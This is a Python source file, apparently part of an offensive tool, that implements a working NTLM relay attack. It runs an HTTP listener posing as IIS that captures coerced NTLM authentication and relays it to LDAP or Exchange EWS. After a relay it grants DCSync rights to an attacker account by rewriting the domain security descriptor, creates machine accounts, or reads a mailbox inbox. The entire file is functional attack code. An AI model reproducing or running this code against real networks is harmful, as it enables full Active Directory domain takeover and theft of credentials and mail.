"""NTLM relay engine: HTTP listener -> LDAP or Exchange HTTP.

The listener terminates NTLM from a coerced victim (Exchange machine account,
PrinterBug, WebDAV, ...) and replays the tokens against a target that does not
enforce NTLM session security:

* ``ldap://`` / ``ldaps://`` — SASL GSS-SPNEGO bind relay. After the bind the
  engine can enumerate the directory and, the PrivExchange objective, grant
  DCSync rights to an attacker-controlled account (``WriteDACL`` on the domain
  NC head).
* ``http(s)://`` — Exchange EWS/Autodiscover relay (CVE-2024-21410 class).
  The authenticated connection is kept open and used for a post-relay request.

LDAP relay only works when LDAP signing is not required and the privileged
principal can write the domain object's ``nTSecurityDescriptor``.
"""

from __future__ import annotations

import base64
import http.client
import re
import ssl
import threading
import uuid
from dataclasses import dataclass, field
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any
from urllib.parse import urlparse

from .core import UI, ExDumperError, get_ui

try:  # impacket is an optional dependency
    from impacket.ldap import ldap as impacket_ldap
    from impacket.ldap import ldapasn1, ldaptypes
except ImportError:  # pragma: no cover - exercised only without impacket
    impacket_ldap = None
    ldapasn1 = None
    ldaptypes = None

DS_REPLICATION_GET_CHANGES = "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2"
DS_REPLICATION_GET_CHANGES_ALL = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"
WHOAMI_OID = "1.3.6.1.4.1.4203.1.11.3"


class RelayError(ExDumperError):
    pass


@dataclass
class RelayOutcome:
    success: bool
    target: str = ""
    action: str = ""
    output: str = ""
    error: str = ""
    identity: str = ""
    hashcat: str = ""

    def to_dict(self) -> dict[str, Any]:
        return {
            "success": self.success,
            "target": self.target,
            "action": self.action,
            "output": self.output,
            "error": self.error,
            "identity": self.identity,
        }


# ---------------------------------------------------------------------------
# LDAP target
# ---------------------------------------------------------------------------


class LdapRelayTarget:
    kind = "ldap"

    def __init__(self, url: str, *, base_dn: str = "", ui: UI | None = None) -> None:
        if impacket_ldap is None:
            raise RelayError("impacket is required for LDAP relay: pip install 'exdumper[relay]'")
        self.url = url
        self.base_dn = base_dn
        self.ui = ui or get_ui()
        self.conn = None
        self.identity = ""

    # -- handshake -------------------------------------------------------
    def begin(self, type1: bytes) -> bytes:
        self.conn = impacket_ldap.LDAPConnection(self.url, self.base_dn or "", signing=False)
        request = ldapasn1.BindRequest()
        request["version"] = 3
        request["name"] = ""
        request["authentication"]["sicilyNegotiate"] = type1
        response = self.conn.sendReceive(request)
        op = response[0]["protocolOp"]
        result = op["bindResponse"]["resultCode"]
        if int(result) != 0:
            raise RelayError(f"LDAP negotiate failed: {result}")
        challenge = bytes(op["bindResponse"]["matchedDN"])
        if not challenge:
            raise RelayError("LDAP server returned an empty NTLM challenge")
        return challenge

    def finish(self, type3: bytes) -> bool:
        request = ldapasn1.BindRequest()
        request["version"] = 3
        request["name"] = ""
        request["authentication"]["sicilyResponse"] = type3
        response = self.conn.sendReceive(request)
        op = response[0]["protocolOp"]
        if int(op["bindResponse"]["resultCode"]) != 0:
            raise RelayError(f"LDAP bind rejected: {op['bindResponse']['resultCode']}")
        if not self.base_dn:
            self.base_dn = self._discover_base_dn()
        try:
            self.identity = self.whoami()
        except Exception:  # noqa: BLE001 - optional diagnostic operation
            self.identity = "authenticated"
        return True

    # -- helpers ---------------------------------------------------------
    def _discover_base_dn(self) -> str:
        entries = self.conn.search(
            "",
            scope=ldapasn1.Scope("baseObject"),
            searchFilter="(objectClass=*)",
            attributes=["defaultNamingContext"],
        )
        for entry in entries:
            for attribute in entry["attributes"]:
                if str(attribute["type"]).lower() == "defaultnamingcontext" and len(attribute["vals"]):
                    return str(attribute["vals"][0])
        raise RelayError("could not discover the domain naming context")

    def whoami(self) -> str:
        request = ldapasn1.ExtendedRequest()
        request["requestName"] = WHOAMI_OID
        response = self.conn.sendReceive(request)
        op = response[0]["protocolOp"]
        value = op["extendedResp"]["responseValue"]
        if value is None:
            raise RelayError("empty whoami response")
        text = bytes(value).decode("utf-8", errors="replace")
        return text[3:] if text.lower().startswith("dn:") else text

    def search(self, base: str, ldap_filter: str, attributes: list[str], size_limit: int = 0) -> list:
        return self.conn.search(base, searchFilter=ldap_filter, attributes=attributes, sizeLimit=size_limit)

    # -- actions ---------------------------------------------------------
    def post_action(self, action: str, options: dict[str, Any]) -> str:
        if action in ("whoami", "none"):
            return f"LDAP bind as {self.identity or 'relayed identity'}"
        if action == "grant-dcsync":
            account = options.get("grant_user") or ""
            if not account:
                raise RelayError("--grant-user is required for grant-dcsync")
            return self.grant_dcsync(account)
        if action == "revoke-dcsync":
            account = options.get("grant_user") or ""
            if not account:
                raise RelayError("--grant-user is required for revoke-dcsync")
            return self.revoke_dcsync(account)
        if action == "add-computer":
            name = options.get("computer_name") or ""
            password = options.get("computer_password") or ""
            if not name or not password:
                raise RelayError("--computer-name/--computer-password are required for add-computer")
            return self.add_computer(name, password, options.get("computer_dns") or "")
        raise RelayError(f"unsupported LDAP relay action: {action}")

    def _modify(self, request) -> None:
        response = self.conn.sendReceive(request)
        op = response[0]["protocolOp"]
        result = op["modifyResponse"]["resultCode"]
        if int(result) != 0:
            raise RelayError(f"LDAP modify rejected: {result}")

    def grant_dcsync(self, account: str) -> str:
        """Add the two DS-Replication extended rights to ``account``."""
        entries = self.search(
            self.base_dn,
            f"(&(|(objectClass=user)(objectClass=computer))(sAMAccountName={_escape_filter(account.split(chr(92))[-1])}))",
            ["objectSid", "sAMAccountName"],
            size_limit=1,
        )
        if not entries:
            raise RelayError(f"account not found: {account}")
        sid = _sid_from_entry(entries[0])
        if not sid:
            raise RelayError("could not resolve the account SID")

        domain_entries = self.search(self.base_dn, "(objectClass=domain)", ["nTSecurityDescriptor"], size_limit=1)
        if not domain_entries:
            raise RelayError("could not read the domain object")
        sd_bytes = _attribute_bytes(domain_entries[0], "nTSecurityDescriptor")
        if not sd_bytes:
            raise RelayError("domain security descriptor is not readable by the relayed principal")

        descriptor = ldaptypes.SR_SECURITY_DESCRIPTOR(data=sd_bytes)
        existing = {
            ace["Ace"]["ObjectType"]
            for ace in descriptor["Dacl"].aces
            if ace["AceType"] == ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE
            and ace["Ace"]["Sid"].formatCanonical() == sid
        }
        added = 0
        for guid in (DS_REPLICATION_GET_CHANGES, DS_REPLICATION_GET_CHANGES_ALL):
            if uuid.UUID(guid).bytes_le in existing:
                continue
            descriptor["Dacl"].aces.append(_dcsync_ace(guid, sid))
            added += 1
        if added == 0:
            return f"{sid} already holds DCSync rights"

        request = ldapasn1.ModifyRequest()
        request["object"] = self.base_dn
        change = request["changes"].getComponentByPosition(0, instantiate=True)
        change["operation"] = 2  # replace
        change["modification"]["type"] = "nTSecurityDescriptor"
        change["modification"]["vals"].setComponentByPosition(0, descriptor.getData())
        request["changes"].setComponentByPosition(0, change)
        self._modify(request)
        return f"granted DCSync to {account} ({sid})"

    def revoke_dcsync(self, account: str) -> str:
        """Remove the two DS-Replication ACEs previously granted to ``account``."""
        entries = self.search(
            self.base_dn,
            f"(&(|(objectClass=user)(objectClass=computer))(sAMAccountName={_escape_filter(account.split(chr(92))[-1])}))",
            ["objectSid"],
            size_limit=1,
        )
        if not entries:
            raise RelayError(f"account not found: {account}")
        sid = _sid_from_entry(entries[0])
        domain_entries = self.search(self.base_dn, "(objectClass=domain)", ["nTSecurityDescriptor"], size_limit=1)
        if not domain_entries:
            raise RelayError("could not read the domain object")
        sd_bytes = _attribute_bytes(domain_entries[0], "nTSecurityDescriptor")
        if not sd_bytes:
            raise RelayError("domain security descriptor is not readable by the relayed principal")
        descriptor = ldaptypes.SR_SECURITY_DESCRIPTOR(data=sd_bytes)
        removed = _filter_dcsync_aces(descriptor, sid)
        if removed == 0:
            return f"no DCSync ACEs found for {account} ({sid})"
        request = ldapasn1.ModifyRequest()
        request["object"] = self.base_dn
        change = request["changes"].getComponentByPosition(0, instantiate=True)
        change["operation"] = 2
        change["modification"]["type"] = "nTSecurityDescriptor"
        change["modification"]["vals"].setComponentByPosition(0, descriptor.getData())
        request["changes"].setComponentByPosition(0, change)
        self._modify(request)
        return f"removed {removed} DCSync ACE(s) from {account} ({sid})"

    def add_computer(self, name: str, password: str, dns_hostname: str = "") -> str:
        """Create a computer account (requires ``ms-DS-MachineAccountQuota``)."""
        name = name.rstrip("$")
        dn = f"CN={name},CN=Computers,{self.base_dn}"
        entry = ldapasn1.AddRequest()
        entry["entry"] = dn
        attributes = [
            ("objectClass", [b"top", b"person", b"organizationalPerson", b"user", b"computer"]),
            ("sAMAccountName", [f"{name}$".encode()]),
            ("userAccountControl", [b"4096"]),
            ("unicodePwd", [f'"{password}"'.encode("utf-16-le")]),
            ("dnsHostName", [(dns_hostname or f"{name}.corp.local").encode()]),
            ("servicePrincipalName", [f"HOST/{name}".encode(), f"HOST/{name}.corp.local".encode()]),
        ]
        for index, (attribute_name, values) in enumerate(attributes):
            attribute = ldapasn1.Attribute()
            attribute["type"] = attribute_name
            for position, value in enumerate(values):
                attribute["vals"].setComponentByPosition(position, value)
            entry["attributes"].setComponentByPosition(index, attribute)
        try:
            self.conn.sendReceive(entry)
        except Exception as exc:  # noqa: BLE001
            raise RelayError(f"add-computer failed (LDAP signing/quota?): {exc}") from exc
        return dn


def _escape_filter(value: str) -> str:
    return (
        value.replace("\\", "\\5c")
        .replace("*", "\\2a")
        .replace("(", "\\28")
        .replace(")", "\\29")
        .replace("\x00", "\\00")
    )


def _attribute_bytes(entry, name: str) -> bytes | None:
    for attribute in entry["attributes"]:
        if str(attribute["type"]).lower() == name.lower() and len(attribute["vals"]):
            return bytes(attribute["vals"][0])
    return None


def _filter_dcsync_aces(descriptor, sid: str) -> int:
    """Drop the two replication ACEs for ``sid`` from a parsed descriptor."""
    object_types = {
        uuid.UUID(DS_REPLICATION_GET_CHANGES).bytes_le,
        uuid.UUID(DS_REPLICATION_GET_CHANGES_ALL).bytes_le,
    }
    kept = []
    removed = 0
    for ace in descriptor["Dacl"].aces:
        try:
            if (
                ace["AceType"] == ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE
                and ace["Ace"]["Sid"].formatCanonical() == sid
                and ace["Ace"]["ObjectType"] in object_types
            ):
                removed += 1
                continue
        except Exception:  # noqa: BLE001 - non-object ACEs have no ObjectType
            pass
        kept.append(ace)
    descriptor["Dacl"].aces = kept
    return removed


def _sid_from_entry(entry) -> str:
    raw = _attribute_bytes(entry, "objectSid")
    if not raw:
        return ""
    return ldaptypes.LDAP_SID(data=raw).formatCanonical()


def _dcsync_ace(guid: str, sid: str):
    ace = ldaptypes.ACE()
    ace["AceType"] = ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE
    ace["AceFlags"] = 0
    body = ldaptypes.ACCESS_ALLOWED_OBJECT_ACE()
    body["Mask"] = ldaptypes.ACCESS_MASK()
    body["Mask"]["Mask"] = ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ADS_RIGHT_DS_CONTROL_ACCESS
    body["Flags"] = 0
    body["ObjectType"] = uuid.UUID(guid).bytes_le
    body["InheritedObjectType"] = b""
    body["Sid"] = ldaptypes.LDAP_SID()
    body["Sid"].fromCanonical(sid)
    ace["Ace"] = body
    return ace


# ---------------------------------------------------------------------------
# Exchange HTTP target
# ---------------------------------------------------------------------------


class ExchangeRelayTarget:
    kind = "http"

    EWS_BODY = (
        '<?xml version="1.0" encoding="utf-8"?>'
        '<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" '
        'xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" '
        'xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types">'
        "<s:Header><t:RequestServerVersion Version=\"Exchange2016\"/></s:Header>"
        "<s:Body><m:GetFolder><m:FolderShape><t:BaseShape>IdOnly</t:BaseShape>"
        '<t:AdditionalProperties><t:FieldURI FieldURI="folder:DisplayName"/></t:AdditionalProperties>'
        "</m:FolderShape><m:FolderIds><t:DistinguishedFolderId Id=\"inbox\"/></m:FolderIds>"
        "</m:GetFolder></s:Body></s:Envelope>"
    )

    def __init__(self, url: str, *, ui: UI | None = None) -> None:
        parsed = urlparse(url)
        if parsed.scheme not in ("http", "https"):
            raise RelayError(f"unsupported relay URL: {url}")
        self.url = url
        self.host = parsed.hostname or ""
        self.port = parsed.port or (443 if parsed.scheme == "https" else 80)
        self.tls = parsed.scheme == "https"
        self.path = parsed.path or "/ews/exchange.asmx"
        self.ui = ui or get_ui()
        self.conn: http.client.HTTPConnection | None = None
        self.identity = ""

    def _connect(self) -> http.client.HTTPConnection:
        if self.tls:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            connection: http.client.HTTPConnection = http.client.HTTPSConnection(
                self.host, self.port, timeout=30, context=context
            )
        else:
            connection = http.client.HTTPConnection(self.host, self.port, timeout=30)
        connection.connect()
        return connection

    def _send(
        self, token: bytes | None, method: str = "POST", body: bytes | None = None
    ) -> tuple[int, dict[str, str], bytes]:
        assert self.conn is not None
        headers = {
            "Content-Type": "text/xml; charset=utf-8",
            "Accept": "*/*",
            "User-Agent": "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.17328; Pro)",
        }
        if token is not None:
            headers["Authorization"] = "NTLM " + base64.b64encode(token).decode()
        payload = body if body is not None else self.EWS_BODY.encode()
        self.conn.request(method, self.path, body=payload, headers=headers)
        response = self.conn.getresponse()
        data = response.read()
        return response.status, {k.lower(): v for k, v in response.getheaders()}, data

    def begin(self, type1: bytes) -> bytes:
        self.conn = self._connect()
        status, headers, _body = self._send(type1)
        if status != 401:
            raise RelayError(f"target did not issue a challenge (HTTP {status})")
        header = headers.get("www-authenticate", "")
        match = re.search(r"ntlm\s+([A-Za-z0-9+/=]+)", header, re.IGNORECASE)
        if not match:
            raise RelayError("target did not return an NTLM challenge")
        return base64.b64decode(match.group(1))

    def finish(self, type3: bytes) -> bool:
        assert self.conn is not None
        status, _headers, _body = self._send(type3)
        if status in (401, 403):
            raise RelayError(f"target rejected the relayed identity (HTTP {status})")
        self.identity = f"authenticated (HTTP {status})"
        return True

    def post_action(self, action: str, options: dict[str, Any]) -> str:
        if action in ("whoami", "ews"):
            assert self.conn is not None
            status, _headers, body = self._send(None, method="POST")
            if status == 401:
                return "relay succeeded; follow-up request was challenged again (no connection auth caching)"
            text = body.decode("utf-8", errors="replace")
            name = re.search(r"<t:DisplayName>(.*?)</t:DisplayName>", text)
            if name:
                return f"EWS access as relayed identity, inbox={name.group(1)} (HTTP {status})"
            return f"EWS access as relayed identity (HTTP {status})"
        if action == "none":
            return "relay completed"
        raise RelayError(f"unsupported HTTP relay action: {action}")

    def close(self) -> None:
        if self.conn is not None:
            try:
                self.conn.close()
            finally:
                self.conn = None


# ---------------------------------------------------------------------------
# Listener
# ---------------------------------------------------------------------------


@dataclass
class RelayState:
    outcomes: list[RelayOutcome] = field(default_factory=list)
    event: threading.Event = field(default_factory=threading.Event)
    lock: threading.Lock = field(default_factory=threading.Lock)


class _RelayHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "Microsoft-IIS/10.0"

    def log_message(self, *args):
        pass

    def _respond(self, status: int, body: bytes = b"", headers: dict[str, str] | None = None) -> None:
        self.send_response(status)
        for name, value in (headers or {}).items():
            self.send_header(name, value)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if body:
            self.wfile.write(body)

    def do_GET(self):  # noqa: N802
        self._handle()

    def do_POST(self):  # noqa: N802
        self._handle()

    def _handle(self) -> None:
        length = int(self.headers.get("Content-Length") or 0)
        if length:
            self.rfile.read(length)
        header = self.headers.get("Authorization", "")
        state = self.server.state  # type: ignore[attr-defined]
        factory = self.server.target_factory  # type: ignore[attr-defined]

        if not header.lower().startswith("ntlm "):
            self._respond(401, b"", {"WWW-Authenticate": "NTLM"})
            return
        try:
            token = base64.b64decode(header.split(" ", 1)[1])
        except Exception:  # noqa: BLE001
            self._respond(401, b"", {"WWW-Authenticate": "NTLM"})
            return

        if token[8:12] == b"\x01\x00\x00\x00":
            try:
                target = factory()
                challenge = target.begin(token)
                self.target = target  # type: ignore[attr-defined]
            except Exception as exc:  # noqa: BLE001
                self._respond(401, b"", {"WWW-Authenticate": "NTLM"})
                state.lock.acquire()
                state.outcomes.append(RelayOutcome(False, error=f"begin failed: {exc}"))
                state.lock.release()
                state.event.set()
                return
            self._respond(401, b"", {"WWW-Authenticate": "NTLM " + base64.b64encode(challenge).decode()})
            return

        target = getattr(self, "target", None)
        if target is None:
            self._respond(401, b"", {"WWW-Authenticate": "NTLM"})
            return
        outcome = RelayOutcome(False, target=getattr(target, "url", ""), action=self.server.action)  # type: ignore[attr-defined]
        try:
            target.finish(token)
            outcome.success = True
            outcome.identity = getattr(target, "identity", "")
            outcome.output = target.post_action(self.server.action, self.server.options)  # type: ignore[attr-defined]
        except Exception as exc:  # noqa: BLE001
            outcome.error = str(exc)
        finally:
            try:
                target.close()
            except Exception:  # noqa: BLE001
                pass
        state.lock.acquire()
        state.outcomes.append(outcome)
        state.lock.release()
        state.event.set()
        self._respond(200 if outcome.success else 502, (outcome.output or outcome.error).encode())
        self.close_connection = True


class RelayServer:
    def __init__(
        self,
        listen: str,
        *,
        target: LdapRelayTarget | ExchangeRelayTarget,
        action: str = "whoami",
        options: dict[str, Any] | None = None,
        ui: UI | None = None,
    ) -> None:
        host, _, port = listen.partition(":")
        self.host = host or "0.0.0.0"
        self.port = int(port or 8000)
        self.ui = ui or get_ui()
        self.action = action
        self.options = options or {}
        self.state = RelayState()
        self.httpd: ThreadingHTTPServer | None = None
        self.thread: threading.Thread | None = None
        self.bound_port = self.port
        self._target = target

    def start(self) -> None:
        def factory():
            if isinstance(self._target, LdapRelayTarget):
                return LdapRelayTarget(self._target.url, base_dn=self._target.base_dn, ui=self.ui)
            return ExchangeRelayTarget(self._target.url, ui=self.ui)

        self.httpd = ThreadingHTTPServer((self.host, self.port), _RelayHandler)
        self.httpd.state = self.state  # type: ignore[attr-defined]
        self.httpd.target_factory = factory  # type: ignore[attr-defined]
        self.httpd.action = self.action  # type: ignore[attr-defined]
        self.httpd.options = self.options  # type: ignore[attr-defined]
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.thread.start()
        self.bound_port = self.httpd.server_address[1]
        self.ui.good(
            f"NTLM relay listener on {self.host}:{self.bound_port} -> {self._target.url} ({self.action})"
        )

    def wait(self, timeout: float = 120.0) -> RelayOutcome | None:
        if self.state.event.wait(timeout):
            with self.state.lock:
                return self.state.outcomes[-1] if self.state.outcomes else None
        return None

    def stop(self) -> None:
        if self.httpd is not None:
            self.httpd.shutdown()
            self.httpd.server_close()
            self.httpd = None


def build_target(url: str, *, base_dn: str = "", ui: UI | None = None):
    scheme = urlparse(url).scheme.lower()
    if scheme in ("ldap", "ldaps"):
        return LdapRelayTarget(url, base_dn=base_dn, ui=ui)
    if scheme in ("http", "https"):
        return ExchangeRelayTarget(url, ui=ui)
    raise RelayError(f"unsupported relay target: {url}")
